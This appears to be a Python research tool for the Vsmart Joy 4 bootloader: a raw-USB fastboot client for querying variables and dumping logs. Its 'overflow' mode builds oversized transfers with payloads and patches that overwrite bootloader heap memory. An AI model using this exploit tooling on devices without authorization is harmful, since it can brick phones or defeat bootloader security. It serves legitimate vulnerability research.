#!/usr/bin/env python3
"""Raw-USB fastboot client for the juniper (Vsmart Joy 4) ABL research.

Runs on the Windows host using pyusb + libusb-1.0 (libusb-package).
The ABL fastboot device enumerates as USB 18d1:4ee7 ("BKG00129482" instance
in the registry, driver service = WinUSB), bulk endpoints EP1 OUT (0x01)
and EP1 IN (0x81) -- see 175_pe32.bin UsbfnDwc3Dxe / 181_pe32.bin UsbDeviceDxe
(ABL arms endpoint index 1, dir 0 for OUT).

Why this exists: the stock fastboot.exe cannot express the oversized
bulk-OUT transfer needed for the RX-buffer overflow test (ABL arms 16 MiB
into a 1 MiB RX buffer after every command reply, sub_37808/sub_381F4).

!!!  SAFETY  !!!
  * Default mode is read-only (list / getvar / cmd / dump).
  * `overflow` REFUSES to run unless --i-understand-risk is passed.  An
    oversized bulk-OUT overwrites ABL heap above the RX buffer; if the
    layout is not what we expect it can crash ABL.  Do not run it on the
    phone until the plan in root/abl_dec/agent_exploit_design.md says so.

Usage:
  python fastboot_rawusb.py list
  python fastboot_rawusb.py getvar max-download-size
  python fastboot_rawusb.py getvar all
  python fastboot_rawusb.py cmd "oem device-info"
  python fastboot_rawusb.py dump --out-dir dumps --raw-log dumps/trace.log
  python fastboot_rawusb.py overflow --size 0x100010 --cmd "getvar:max-download-size" \
         --fill 0x41 --chunk 65536 --i-understand-risk
  python fastboot_rawusb.py overflow --payload-file payload.bin \
         --patch 0x100000:deadbeef --i-understand-risk

Protocol notes (from root/abl_dec):
  * Replies are standard fastboot packets: 4-byte tag + payload (INFO, TEXT,
    DATA, OKAY, FAIL).  `getvar:all` sends one INFO packet per
    "name:value" pair (sub_3D680/0x3B120) and a final OKAY.
  * `oem get_bk_log` (handler sub_3D2A4 in the sub_3CCC4 blob, lines
    358-409) is NOT a normal tagged upload: after the command the device
    sends a raw 64-byte ASCII header "UPLOAD_DATA_<hexsize>_<filename>" (no
    fastboot tag) followed by ceil(size/0x8000) raw bulk-IN Send() chunks of
    0x8000 bytes each (bl_log.bin from 0x62000000, 0x100000 bytes; then,
    if the kernel checksum matches, kern_log.bin), and finally a normal
    OKAY.  sub_3AE64 only waits for the IN-complete event after each Send,
    so the host must read exactly 0x8000 bytes per chunk (it supplies no
    ack).  `dump` also understands a tagged DATA:xxxxxxxx header as a
    fallback (documented assumption) and can log every packet via
    --raw-log.
  * The embedded command of the overflow buffer is parsed from the first
    min(len, 64) bytes of RX (sub_395D0 writes a NUL at buf[min(len,64)]),
    so bytes 0..63 of the buffer are the command string (a fill byte of
    0x00 gives a clean command; the historical default fill 0x41 appends
    'A' bytes to the command name).
"""
from __future__ import annotations

import argparse
import re
import sys
import time
from pathlib import Path
from typing import Any, Iterable, NoReturn, Sequence

try:
    import usb.core  # type: ignore[import-not-found]
    import usb.util  # type: ignore[import-not-found]
    import libusb_package  # type: ignore[import-not-found]

    USB_AVAILABLE = True
    _USB_IMPORT_ERROR: Exception | None = None
except ImportError as _e:  # pragma: no cover - depends on interpreter env
    usb = None  # type: ignore[assignment]
    libusb_package = None  # type: ignore[assignment]
    USB_AVAILABLE = False
    _USB_IMPORT_ERROR = _e

FASTBOOT_VID = 0x18D1
FASTBOOT_PID = 0x4EE7
MPS = 512  # high-speed bulk max packet size as configured by ABL (UsbfnMaxSpeed)
RX_BUFFER_SIZE = 0x100000  # qword_6B378 allocation (sub_37AAC line 121)
REARM_SIZE = 0x1000000  # sub_381F4() command-mode re-arm length
MAX_COMMAND_LEN = 4096
EMBEDDED_CMD_WINDOW = 64  # sub_395D0 parses min(len, 64) bytes of RX
DEFAULT_CHUNK = 1 << 16
DEFAULT_DUMP_CHUNK = 0x8000  # per-Send chunk size in the oem get_bk_log loop
DEFAULT_OVERFLOW_SIZE = 0x100010
DEFAULT_DUMP_MAX_BYTES = 0x10000000

UPLOAD_HEADER_RE = re.compile(rb"^UPLOAD_DATA_([0-9A-Fa-f]+)_(.+)$")
HEX8_RE = re.compile(r"^[0-9A-Fa-f]{8}$")
_SAFE_FILENAME_RE = re.compile(r"[^A-Za-z0-9._-]+")

if usb is not None:  # pragma: no branch - depends on interpreter env
    _USB_TIMEOUT_ERRORS: tuple[type[BaseException], ...] = (
        getattr(usb.core, "USBTimeoutError", TimeoutError),
        TimeoutError,
    )
else:  # pragma: no cover - exercised with the system python
    _USB_TIMEOUT_ERRORS = (TimeoutError,)


# --------------------------------------------------------------------------
# pyusb / libusb discovery (only needed by the hardware commands)
# --------------------------------------------------------------------------
def _fail_missing_usb() -> NoReturn:
    print("missing dependency (%s); use the venv:" % _USB_IMPORT_ERROR, file=sys.stderr)
    print(r"  root\tools\rawusb_venv\Scripts\python.exe " + __file__, file=sys.stderr)
    raise SystemExit(2)


def get_backend() -> Any:
    if usb is None or libusb_package is None:
        _fail_missing_usb()
    return libusb_package.get_libusb1_backend()


def find_fastboot(backend: Any = None) -> Any:
    if usb is None or libusb_package is None:
        _fail_missing_usb()
    backend = backend or get_backend()
    dev: Any = usb.core.find(idVendor=FASTBOOT_VID, idProduct=FASTBOOT_PID, backend=backend)
    return dev


def list_devices() -> None:
    if usb is None:
        _fail_missing_usb()
    backend = get_backend()
    found: Any = usb.core.find(find_all=True, backend=backend)
    if found is None:
        return
    for d in found:
        print("vid=%04x pid=%04x bus=%s addr=%s class=%s cfg=%s"
              % (d.idVendor, d.idProduct, d.bus, d.address, d.bDeviceClass, d.bNumConfigurations))


# --------------------------------------------------------------------------
# Pure fastboot protocol / buffer helpers (unit-tested, no hardware)
# --------------------------------------------------------------------------
def encode_command(cmd: str | bytes) -> bytes:
    """Encode a fastboot command string (no NUL; the device NUL-terminates)."""
    if isinstance(cmd, str):
        cmd = cmd.encode("ascii")
    data = bytes(cmd)
    if not data:
        raise ValueError("empty fastboot command")
    if len(data) > MAX_COMMAND_LEN:
        raise ValueError("command too long (%d > %d)" % (len(data), MAX_COMMAND_LEN))
    if b"\0" in data:
        raise ValueError("fastboot command must not contain NUL")
    return data


def encode_packet(tag: str | bytes, payload: str | bytes = b"") -> bytes:
    """Build a fastboot reply packet: 4-byte tag followed by payload."""
    if isinstance(tag, str):
        tag = tag.encode("ascii")
    tag_b = bytes(tag)
    if len(tag_b) != 4:
        raise ValueError("fastboot tag must be exactly 4 bytes: %r" % (tag_b,))
    if isinstance(payload, str):
        payload = payload.encode("latin1")
    return tag_b + bytes(payload)


def decode_packet(pkt: bytes) -> tuple[bytes, bytes]:
    """Split a received fastboot packet into (tag, payload)."""
    data = bytes(pkt)
    if len(data) < 4:
        raise ValueError("fastboot packet too short (%d bytes)" % len(data))
    return data[:4], data[4:]


def parse_info_line(payload: bytes) -> tuple[str, str]:
    """Parse an INFO payload ("name:value") into (name, value).

    Splits at the *last* colon so "partition-size:fsg: 0xA00000" becomes
    ("partition-size:fsg", "0xA00000").  Without a colon the whole line is
    the name and the value is empty.
    """
    text = bytes(payload).split(b"\0", 1)[0].decode("latin1", "replace").strip()
    if ":" in text:
        key, value = text.rsplit(":", 1)
        return key.strip(), value.strip()
    return text, ""


def parse_getvar_lines(lines: Iterable[bytes]) -> list[tuple[str, str]]:
    """Parse the INFO payloads of a `getvar:all` reply into (name, value)."""
    out: list[tuple[str, str]] = []
    for line in lines:
        if not bytes(line).split(b"\0", 1)[0].strip():
            continue
        out.append(parse_info_line(line))
    return out


def parse_patch_spec(spec: str) -> tuple[int, bytes]:
    """Parse an `OFFSET:HEXBYTES` patch specification (offset may be 0x-prefixed)."""
    if ":" not in spec:
        raise ValueError("patch must be OFFSET:HEXBYTES, got %r" % (spec,))
    off_s, hex_s = spec.split(":", 1)
    offset = int(off_s, 0)
    if offset < 0:
        raise ValueError("patch offset must be >= 0, got %r" % (off_s,))
    hex_s = "".join(hex_s.split())
    if hex_s[:2].lower() == "0x":
        hex_s = hex_s[2:]
    if not hex_s:
        raise ValueError("empty patch data in %r" % (spec,))
    try:
        data = bytes.fromhex(hex_s)
    except ValueError as e:
        raise ValueError("bad patch hex data in %r: %s" % (spec, e)) from None
    return offset, data


def apply_patches(buf: bytearray, patches: Iterable[tuple[int, bytes]] | None) -> bytearray:
    """Apply (offset, bytes) patches to `buf` in order; later patches override earlier."""
    if not patches:
        return buf
    for offset, data in patches:
        if offset < 0:
            raise ValueError("patch offset must be >= 0: %d" % offset)
        data_b = bytes(data)
        end = offset + len(data_b)
        if end > len(buf):
            raise ValueError("patch [%#x, %#x) is out of range for a %#x-byte buffer"
                             % (offset, end, len(buf)))
        buf[offset:end] = data_b
    return buf


def validate_overflow_transfer(size: int) -> None:
    """Guard rails for the overflow bulk-OUT transfer length.

    * The armed request is 16 MiB into a 1 MiB buffer, so sizes outside
      (0x100000, 0x1000000] are not the overflow under test.
    * ABL's DWC3 DwcPrepareURB rejects non-MPS-aligned OUT URBs and a transfer
      only completes before the armed length on a short packet, so the total
      must not be a multiple of 512 -- unless it is exactly the 0x1000000-byte
      arm length, which completes by length.
    """
    if not (RX_BUFFER_SIZE < size <= REARM_SIZE):
        raise ValueError("size must be in (0x100000, 0x1000000], got %#x" % size)
    if size % MPS == 0 and size != REARM_SIZE:
        raise ValueError(
            "size %#x is a multiple of MPS (%d): the bulk-OUT transfer would not end "
            "with a short packet and ABL would stay armed for more data "
            "(use the exact 0x1000000 arm length instead)" % (size, MPS))


def chunk_plan(total_size: int, chunk_size: int = DEFAULT_CHUNK, mps: int = MPS) -> list[int]:
    """Split a bulk-OUT transfer into per-URB write sizes.

    All non-final chunks are a multiple of MPS (DwcPrepareURB rejects
    non-aligned OUT lengths); the final chunk is < chunk_size (and short,
    i.e. not a multiple of MPS, when total_size % MPS != 0; otherwise it is
    an exact MPS multiple and a ZLP would be needed to terminate).
    chunk_size is rounded down to a multiple of mps; it must be >= mps.
    """
    if total_size <= 0:
        raise ValueError("total_size must be positive")
    if mps <= 0:
        raise ValueError("mps must be positive")
    if chunk_size <= 0:
        raise ValueError("chunk_size must be positive")
    chunk = (chunk_size // mps) * mps
    if chunk == 0:
        raise ValueError("chunk_size must be >= MPS (%d), got %d" % (mps, chunk_size))
    plan: list[int] = []
    remaining = total_size
    while remaining > chunk:
        plan.append(chunk)
        remaining -= chunk
    plan.append(remaining)
    return plan


def build_overflow_buffer(cmd: str | bytes | None = None, size: int | None = None,
                          fill: int = 0x41, patches: Iterable[tuple[int, bytes]] | None = None,
                          payload: bytes | None = None) -> bytes:
    """Build the single bulk-OUT buffer sent by the overflow sequence.

    Two base images:
      * `payload` -- full prebuilt bytes (e.g. --payload-file); `cmd` must be
        None; if `size` is given it must equal len(payload).
      * `cmd` + `size` + `fill` -- `cmd` at offset 0, `fill` repeated to `size`.
    `patches` (offset, bytes) are applied afterwards in order (later wins).
    The result length must be in the overflow range (0x100000, 0x1000000].
    """
    if payload is not None:
        if cmd is not None:
            raise ValueError("pass either payload or cmd/fill, not both")
        buf = bytearray(payload)
        if size is not None and size != len(buf):
            raise ValueError("size %d does not match payload length %d" % (size, len(buf)))
        size = len(buf)
    else:
        if cmd is None:
            raise ValueError("cmd or payload is required")
        if cmd == b"" or cmd == "":
            cmd_b = b""
        else:
            cmd_b = encode_command(cmd)
        if len(cmd_b) > EMBEDDED_CMD_WINDOW:
            raise ValueError("embedded command must fit in the 64-byte parse window")
        if size is None:
            raise ValueError("size is required with cmd/fill")
        if size <= 0:
            raise ValueError("size must be positive")
        if size < len(cmd_b):
            raise ValueError("size %d smaller than command (%d bytes)" % (size, len(cmd_b)))
        if not 0 <= fill <= 0xFF:
            raise ValueError("fill must be a byte (0..255), got %r" % (fill,))
        buf = bytearray([fill]) * size
        buf[:len(cmd_b)] = cmd_b
    validate_overflow_transfer(size)
    apply_patches(buf, patches)
    return bytes(buf)


def parse_upload_header(pkt: bytes) -> tuple[int, str | None] | None:
    """Recognise a dump/upload header packet; returns (size, filename|None).

    Two framings are understood:
      * raw 64-byte ABL header ``UPLOAD_DATA_<hexsize>_<filename>`` (no fastboot
        tag) -- emitted by the ``oem get_bk_log`` handler before each blob;
      * tagged ``DATA`` + 8 hex digits (classic fastboot ``DATA:xxxxxxxx``)
        -- filename is None.
    Returns None for any other packet.
    """
    raw = bytes(pkt)
    text = raw.split(b"\0", 1)[0]
    m = UPLOAD_HEADER_RE.match(text)
    if m:
        size = int(m.group(1), 16)
        name = m.group(2).decode("latin1", "replace").strip()
        if not name:
            raise ValueError("UPLOAD_DATA header without a filename: %r" % (raw,))
        return size, name
    if len(raw) >= 12 and raw[:4] == b"DATA":
        try:
            hexpart = raw[4:12].decode("ascii")
        except UnicodeDecodeError:
            return None
        if HEX8_RE.match(hexpart):
            return int(hexpart, 16), None
    return None


def _safe_filename(name: str, default: str = "dump.bin") -> str:
    """Sanitize a device-supplied filename to a single safe path component."""
    base = name.replace("\\", "/").split("/")[-1]
    base = _SAFE_FILENAME_RE.sub("_", base).strip("._")
    return base or default


def _packet_preview(data: bytes, limit: int = 48) -> str:
    head = data[:limit]
    hx = head.hex()
    asc = "".join(chr(b) if 32 <= b < 127 else "." for b in head)
    suffix = "" if len(data) <= limit else " (+%d B)" % (len(data) - limit)
    return "hex=%s ascii=|%s|%s" % (hx, asc, suffix)


class PacketLogger:
    """Append-only text trace of every USB packet (direction, length, preview).

    One line per packet: timestamp, IN/OUT, length, hex + ASCII preview of the
    first `preview_bytes` bytes.  This is the "raw capture" fallback when a
    device's dump framing is not one of the recognised ones.
    """

    def __init__(self, path: str | Path, preview_bytes: int = 48):
        self.path = Path(path)
        self.preview_bytes = preview_bytes
        self._fh: Any = None
        self._t0 = time.monotonic()

    def open(self) -> "PacketLogger":
        if self._fh is None:
            self.path.parent.mkdir(parents=True, exist_ok=True)
            self._fh = self.path.open("a", encoding="utf-8")
            self._fh.write("# raw fastboot packet log %s\n"
                           % time.strftime("%Y-%m-%d %H:%M:%S"))
        return self

    def close(self) -> None:
        if self._fh is not None:
            self._fh.close()
            self._fh = None

    def log(self, direction: str, data: bytes) -> None:
        if self._fh is None:
            self.open()
        fh = self._fh
        if fh is None:  # pragma: no cover - open() either opens or raises
            raise RuntimeError("PacketLogger is not open")
        data = bytes(data)
        dt = time.monotonic() - self._t0
        fh.write("%9.3f %-3s len=%-6d %s\n"
                 % (dt, direction, len(data), _packet_preview(data, self.preview_bytes)))
        fh.flush()

    def __enter__(self) -> "PacketLogger":
        return self.open()

    def __exit__(self, *exc: Any) -> None:
        self.close()


# --------------------------------------------------------------------------
# Protocol engine (works over any bulk IN/OUT endpoint pair; fakeable in tests)
# --------------------------------------------------------------------------
class FastbootProtocol:
    """Fastboot command/reply logic over bulk OUT (ep_out) / IN (ep_in) objects.

    Endpoint objects only need ``write(data, timeout=...) -> int`` and
    ``read(size, timeout=...) -> bytes-like``.
    """

    def __init__(self, ep_out: Any, ep_in: Any, timeout_ms: int = 5000):
        if ep_out is None or ep_in is None:
            raise ValueError("bulk endpoints must not be None")
        self.ep_out = ep_out
        self.ep_in = ep_in
        self.timeout_ms = timeout_ms
        self.raw_log: PacketLogger | None = None
        self.echo_info = True

    # ---- low level -----------------------------------------------------
    def _log_packet(self, direction: str, data: bytes) -> None:
        if self.raw_log is not None:
            self.raw_log.log(direction, data)

    def bulk_out(self, data: bytes, timeout_ms: int | None = None) -> int:
        data = bytes(data)
        self._log_packet("OUT", data)
        return self.ep_out.write(data, timeout=timeout_ms or self.timeout_ms)

    def read_packet(self, size: int = 256, timeout_ms: int | None = None) -> bytes:
        try:
            data = bytes(self.ep_in.read(size, timeout=timeout_ms or self.timeout_ms))
        except _USB_TIMEOUT_ERRORS:
            return b""
        self._log_packet("IN", data)
        return data

    def read_response(self, collect_info: list[bytes] | None = None,
                      echo_info: bool | None = None) -> tuple[bytes, bytes]:
        """Read fastboot reply packets until OKAY/FAIL/DATA (INFO/TEXT skipped).

        INFO/TEXT payloads are printed as "(bootloader) ..." (unless
        echo_info is False) and appended to collect_info when supplied.
        Returns (b"", b"<timeout>") if no packet arrives.
        """
        if echo_info is None:
            echo_info = self.echo_info
        while True:
            pkt = self.read_packet(256)
            if not pkt:
                return b"", b"<timeout>"
            try:
                tag, payload = decode_packet(pkt)
            except ValueError:
                return b"", pkt
            if tag in (b"INFO", b"TEXT"):
                clean = payload.split(b"\0", 1)[0]
                if echo_info:
                    print("(bootloader) %s" % clean.decode("latin1", "replace").rstrip())
                if collect_info is not None:
                    collect_info.append(clean)
                continue
            return tag, payload

    # ---- fastboot protocol --------------------------------------------
    def send_command(self, cmd: str | bytes, collect_info: list[bytes] | None = None,
                     echo_info: bool | None = None) -> tuple[bytes, bytes]:
        data = encode_command(cmd)
        n = self.bulk_out(data)
        if n != len(data):
            raise IOError("short bulk OUT write %d/%d" % (n, len(data)))
        return self.read_response(collect_info=collect_info, echo_info=echo_info)

    def getvar(self, name: str) -> Any:
        tag, payload = self.send_command("getvar:" + name)
        if tag == b"OKAY":
            return payload.split(b"\0", 1)[0].decode("latin1", "replace")
        return None, tag, payload

    def getvar_all(self, echo_info: bool | None = None) -> tuple[list[tuple[str, str]], bytes, bytes]:
        """Send `getvar:all` and parse the INFO "name:value" lines.

        ABL (sub_3D680) sends one INFO packet per variable and a final OKAY.
        Returns (variables, final_tag, final_payload).
        """
        info: list[bytes] = []
        tag, payload = self.send_command("getvar:all", collect_info=info, echo_info=echo_info)
        return parse_getvar_lines(info), tag, payload

    def download(self, data: bytes) -> tuple[bytes, bytes]:
        data = bytes(data)
        tag, payload = self.send_command("download:%08x" % len(data))
        if tag != b"DATA":
            raise IOError("download refused: %r %r" % (tag, payload))
        # data phase: chunks that are a multiple of MPS keep the transfer open,
        # final chunk (short) terminates it
        off = 0
        while off < len(data):
            n = min(1 << 18, len(data) - off)
            chunk = data[off:off + n]
            written = self.bulk_out(chunk, timeout_ms=max(self.timeout_ms, 10000))
            if written != n:
                raise IOError("short bulk OUT write %d/%d at %#x" % (written, n, off))
            off += n
        return self.read_response()

    def dump(self, cmd: str = "oem get_bk_log", out_dir: str | Path = ".",
             out_file: str | Path | None = None, chunk_size: int = DEFAULT_DUMP_CHUNK,
             max_bytes: int = DEFAULT_DUMP_MAX_BYTES,
             raw_log: "PacketLogger | str | Path | None" = None,
             verbose: bool = False) -> list[dict[str, Any]]:
        """Run an upload/dump command (default ``oem get_bk_log``) and save blobs.

        Framings handled:
          1. ABL ``UPLOAD_DATA_<hexsize>_<filename>`` raw 64-byte header, then
             ceil(size/chunk_size) raw IN transfers of exactly chunk_size
             bytes (0x8000 on this ABL -- one UsbDevice.Send per chunk; the
             final chunk is still 0x8000 bytes and the header size is
             authoritative), repeated for bl_log.bin/kern_log.bin, then OKAY.
          2. Fallback ``DATA`` + 8 hex digits header: the body is read in
             chunk_size pieces until `size` bytes arrived, then OKAY is
             expected.  (Assumption: the device sends no padding beyond the
             declared size; if the framing differs, use raw_log to capture
             every packet.)
        INFO/TEXT lines are printed; FAIL raises IOError.
        Files are written binary-safe; header names are sanitized to a single
        path component inside out_dir.  If out_file is given all streams are
        concatenated into that one file instead.
        Returns a list of {name, path, declared_size, written, framing}.
        """
        if chunk_size <= 0:
            raise ValueError("chunk_size must be positive")
        if max_bytes <= 0:
            raise ValueError("max_bytes must be positive")
        data_cmd = encode_command(cmd)

        prev_log = self.raw_log
        logger: PacketLogger | None = None
        if raw_log is not None:
            logger = raw_log if isinstance(raw_log, PacketLogger) else PacketLogger(raw_log)
            logger.open()
            self.raw_log = logger

        shared_fh: Any = None
        try:
            n = self.bulk_out(data_cmd)
            if n != len(data_cmd):
                raise IOError("short bulk OUT write %d/%d" % (n, len(data_cmd)))

            out_path = Path(out_file) if out_file is not None else None
            out_dir_path = Path(out_dir)
            if out_path is not None:
                out_path.parent.mkdir(parents=True, exist_ok=True)
                shared_fh = out_path.open("wb")
            else:
                out_dir_path.mkdir(parents=True, exist_ok=True)

            results: list[dict[str, Any]] = []
            total_written = 0
            unnamed_index = 0

            while True:
                pkt = self.read_packet(EMBEDDED_CMD_WINDOW)
                if not pkt:
                    raise IOError("timeout waiting for reply to %r" % cmd)
                if len(pkt) < 4:
                    raise IOError("short fastboot packet (%d bytes): %r" % (len(pkt), pkt))
                tag = pkt[:4]
                if tag in (b"INFO", b"TEXT"):
                    text = pkt[4:].split(b"\0", 1)[0].decode("latin1", "replace").rstrip()
                    print("(bootloader) %s" % text)
                    continue
                if tag == b"FAIL":
                    msg = pkt[4:].split(b"\0", 1)[0].decode("latin1", "replace")
                    raise IOError("device FAIL: %s" % msg)
                if tag == b"OKAY":
                    msg = pkt[4:].split(b"\0", 1)[0].decode("latin1", "replace")
                    if msg:
                        print("(bootloader) %s" % msg)
                    break

                hdr = parse_upload_header(pkt)
                if hdr is None:
                    raise IOError("unexpected reply packet (len=%d): %r" % (len(pkt), pkt[:64]))
                size, name = hdr
                if size > max_bytes or total_written + size > max_bytes:
                    raise IOError("dump size %#x exceeds max_bytes %#x" % (size, max_bytes))
                upload_framing = name is not None
                if name is None:
                    name = "dump.bin" if not results else "dump_%d.bin" % unnamed_index
                    unnamed_index += 1

                if shared_fh is not None:
                    fh = shared_fh
                    path = out_path
                else:
                    path = out_dir_path / _safe_filename(name)
                    fh = path.open("wb")

                written = 0
                try:
                    if upload_framing:
                        n_chunks = (size + chunk_size - 1) // chunk_size
                        for idx in range(n_chunks):
                            chunk = self.read_packet(chunk_size)
                            if not chunk:
                                raise IOError("timeout reading %s chunk %d/%d"
                                              % (name, idx + 1, n_chunks))
                            if len(chunk) < chunk_size and idx != n_chunks - 1:
                                raise IOError("short IN transfer %d/%d in %s chunk %d/%d"
                                              % (len(chunk), chunk_size, name, idx + 1, n_chunks))
                            take = chunk[: size - written]
                            if take:
                                fh.write(take)
                                written += len(take)
                            if verbose:
                                print("  %s chunk %d/%d: +%#x (%d/%d)"
                                      % (name, idx + 1, n_chunks, len(take), written, size),
                                      flush=True)
                    else:
                        remaining = size
                        while remaining > 0:
                            want = min(chunk_size, remaining)
                            chunk = self.read_packet(want)
                            if not chunk:
                                raise IOError("timeout reading %s body (%d/%d bytes)"
                                              % (name, written, size))
                            chunk = chunk[:remaining]
                            fh.write(chunk)
                            written += len(chunk)
                            remaining -= len(chunk)
                            if verbose:
                                print("  %s: +%#x (%d/%d)" % (name, len(chunk), written, size),
                                      flush=True)
                    if written != size:
                        raise IOError("incomplete %s: got %d of %d bytes" % (name, written, size))
                finally:
                    if shared_fh is None:
                        fh.close()

                total_written += written
                results.append({
                    "name": name,
                    "path": str(path),
                    "declared_size": size,
                    "written": written,
                    "framing": "UPLOAD_DATA" if upload_framing else "DATA",
                })
                if verbose:
                    print("  saved %s: %d/%d bytes -> %s" % (name, written, size, path), flush=True)
                # Next packet is either another UPLOAD_DATA header or OKAY/FAIL.
            return results
        finally:
            if shared_fh is not None:
                shared_fh.close()
            self.raw_log = prev_log
            if logger is not None:
                logger.close()

    def send_overflow_buffer(self, buf: bytes, chunk: int = DEFAULT_CHUNK,
                             arm_first: bool = True, verbose: bool = False) -> tuple[bytes, bytes]:
        """Send an already-built overflow buffer as the oversized bulk-OUT."""
        buf = bytes(buf)
        validate_overflow_transfer(len(buf))
        plan = chunk_plan(len(buf), chunk)
        if arm_first:
            tag, resp = self.send_command("getvar:max-download-size")
            print("arm cmd -> %r %r" % (tag, resp))
        off = 0
        t0 = time.monotonic()
        total_chunks = len(plan)
        for idx, n in enumerate(plan, 1):
            written = self.bulk_out(buf[off:off + n], timeout_ms=max(self.timeout_ms, 15000))
            if written != n:
                raise IOError("short write %d/%d at offset %#x (chunk %d/%d)"
                              % (written, n, off, idx, total_chunks))
            if verbose:
                print("  chunk %d/%d: off=%#x len=%#x (%.2fs)"
                      % (idx, total_chunks, off, n, time.monotonic() - t0), flush=True)
            off += n
        if verbose:
            print("  sent %#x bytes in %d chunks in %.2fs; waiting for reply"
                  % (len(buf), total_chunks, time.monotonic() - t0), flush=True)
        return self.read_response()

    def overflow(self, size: int | None = None, cmd: str | bytes | None = None,
                 fill: int = 0x41, chunk: int = DEFAULT_CHUNK, arm_first: bool = True,
                 payload: bytes | None = None,
                 patches: Iterable[tuple[int, bytes]] | None = None,
                 verbose: bool = False) -> tuple[bytes, bytes]:
        """Send one oversized bulk-OUT after the device has re-armed 16 MiB.

        Sequence (ABL sub_37808 / sub_393D0 / sub_395D0):
          1. send a normal command; ABL replies and re-arms bulk-OUT with
             sub_381F4() = 0x1000000 bytes into qword_6B378 (1 MiB RX buffer)
          2. send `size` bytes bulk-OUT; bytes beyond 0x100000 overwrite the
             ABL heap at [RX+0x100000, RX+size)
          3. the transfer must end with a short packet (size % MPS != 0) so
             DWC3 completes the URB and ABL runs the command embedded at
             RX[0..64) on the overflowed buffer.
        `payload` (prebuilt bytes) or `cmd`/`size`/`fill`, plus optional
        `patches`, build the buffer via build_overflow_buffer().
        """
        buf = build_overflow_buffer(cmd=cmd, size=size, fill=fill,
                                    patches=patches, payload=payload)
        return self.send_overflow_buffer(buf, chunk=chunk, arm_first=arm_first, verbose=verbose)


# --------------------------------------------------------------------------
# Hardware transport (pyusb / WinUSB)
# --------------------------------------------------------------------------
class FastbootRaw(FastbootProtocol):
    """USB discovery using pyusb + libusb-1.0, then FastbootProtocol over EP1."""

    def __init__(self, dev: Any = None, timeout_ms: int = 5000):
        if usb is None:
            _fail_missing_usb()
        self.backend = get_backend()
        self.dev = dev or find_fastboot(self.backend)
        if self.dev is None:
            raise SystemExit("fastboot device %04x:%04x not found (phone must be in fastboot)"
                             % (FASTBOOT_VID, FASTBOOT_PID))
        try:
            self.dev.set_configuration()
        except usb.core.USBError:
            pass  # already configured / WinUSB
        self.cfg = self.dev.get_active_configuration()
        self.intf = self.cfg[(0, 0)]
        try:
            usb.util.claim_interface(self.dev, 0)
        except usb.core.USBError as e:
            print("claim_interface: %s (continuing)" % e, file=sys.stderr)
        ep_out: Any = None
        ep_in: Any = None
        for ep in self.intf:
            if usb.util.endpoint_direction(ep.bEndpointAddress) == usb.util.ENDPOINT_OUT:
                if ep_out is None or ep.bEndpointAddress == 0x01:
                    ep_out = ep
            else:
                if ep_in is None or ep.bEndpointAddress == 0x81:
                    ep_in = ep
        if ep_out is None or ep_in is None:
            raise SystemExit("could not find bulk in/out endpoints on interface 0")
        ep_out.wTimeout = timeout_ms
        ep_in.wTimeout = timeout_ms
        super().__init__(ep_out, ep_in, timeout_ms=timeout_ms)


# --------------------------------------------------------------------------
# CLI
# --------------------------------------------------------------------------
def build_arg_parser() -> argparse.ArgumentParser:
    ap = argparse.ArgumentParser(description="raw-USB fastboot client (juniper research)")
    sub = ap.add_subparsers(dest="what", required=True)

    sub.add_parser("list", help="list USB devices")

    g = sub.add_parser("getvar", help="getvar:<name>; use 'all' for getvar:all")
    g.add_argument("name")
    g.add_argument("--timeout-ms", type=int, default=5000)

    c = sub.add_parser("cmd", help="send a raw fastboot command string")
    c.add_argument("command", help="exact command bytes, e.g. 'oem device-info'")
    c.add_argument("--timeout-ms", type=int, default=5000)
    c.add_argument("--raw-log", metavar="FILE", help="log every packet (hex+ascii) to FILE")

    d = sub.add_parser("dump", help="run an upload/dump command (default: oem get_bk_log)")
    d.add_argument("--cmd", default="oem get_bk_log",
                   help="dump command to send (default: 'oem get_bk_log')")
    d.add_argument("--out-dir", default=".", help="directory for header-named files (default .)")
    d.add_argument("--out", default=None,
                   help="write all streams to this single file instead of --out-dir")
    d.add_argument("--chunk-size", type=lambda x: int(x, 0), default=DEFAULT_DUMP_CHUNK,
                   help="per-chunk bulk-IN size (default 0x8000, matches ABL Send size)")
    d.add_argument("--max-bytes", type=lambda x: int(x, 0), default=DEFAULT_DUMP_MAX_BYTES)
    d.add_argument("--raw-log", metavar="FILE",
                   help="log every IN/OUT packet (len + hex/ascii preview) to FILE")
    d.add_argument("--timeout-ms", type=int, default=5000)
    d.add_argument("-v", "--verbose", action="store_true")

    o = sub.add_parser("overflow", help="oversized bulk-OUT overflow test (needs --i-understand-risk)")
    o.add_argument("--size", type=lambda x: int(x, 0), default=None,
                   help="transfer size in (0x100000, 0x1000000], not a multiple of 512 "
                        "(default 0x100010, or the payload file length)")
    o.add_argument("--cmd", default=None,
                   help="command embedded at offset 0 (default getvar:max-download-size "
                        "when not using --payload-file)")
    o.add_argument("--fill", type=lambda x: int(x, 0), default=None,
                   help="fill byte for the buffer (default 0x41; not with --payload-file)")
    o.add_argument("--payload-file", metavar="FILE", default=None,
                   help="send this prebuilt payload instead of --cmd/--fill")
    o.add_argument("--patch", action="append", default=[], metavar="OFF:HEXBYTES",
                   help="patch bytes at offset (repeatable, applied in order after the base image)")
    o.add_argument("--chunk", type=lambda x: int(x, 0), default=DEFAULT_CHUNK)
    o.add_argument("--no-arm-first", action="store_true")
    o.add_argument("--timeout-ms", type=int, default=5000)
    o.add_argument("-v", "--verbose", action="store_true")
    o.add_argument("--i-understand-risk", action="store_true")
    return ap


def main(argv: Sequence[str] | None = None) -> None:
    ap = build_arg_parser()
    a = ap.parse_args(argv)

    if a.what == "list":
        list_devices()
        return

    if a.what == "getvar":
        fb = FastbootRaw(timeout_ms=a.timeout_ms)
        if a.name == "all":
            variables, tag, payload = fb.getvar_all(echo_info=False)
            if tag != b"OKAY":
                print("getvar:all failed -> %r %r" % (tag, payload), file=sys.stderr)
                raise SystemExit(1)
            for key, value in variables:
                print("%s: %s" % (key, value) if value else "%s:" % key)
        else:
            print(fb.getvar(a.name))
        return

    if a.what == "cmd":
        if len(a.command.encode("ascii", "replace")) > EMBEDDED_CMD_WINDOW:
            print("note: ABL parses at most %d command bytes (sub_395D0)" % EMBEDDED_CMD_WINDOW,
                  file=sys.stderr)
        fb = FastbootRaw(timeout_ms=a.timeout_ms)
        logger = PacketLogger(a.raw_log).open() if a.raw_log else None
        if logger is not None:
            fb.raw_log = logger
        try:
            try:
                tag, payload = fb.send_command(a.command)
            except (ValueError, IOError) as e:
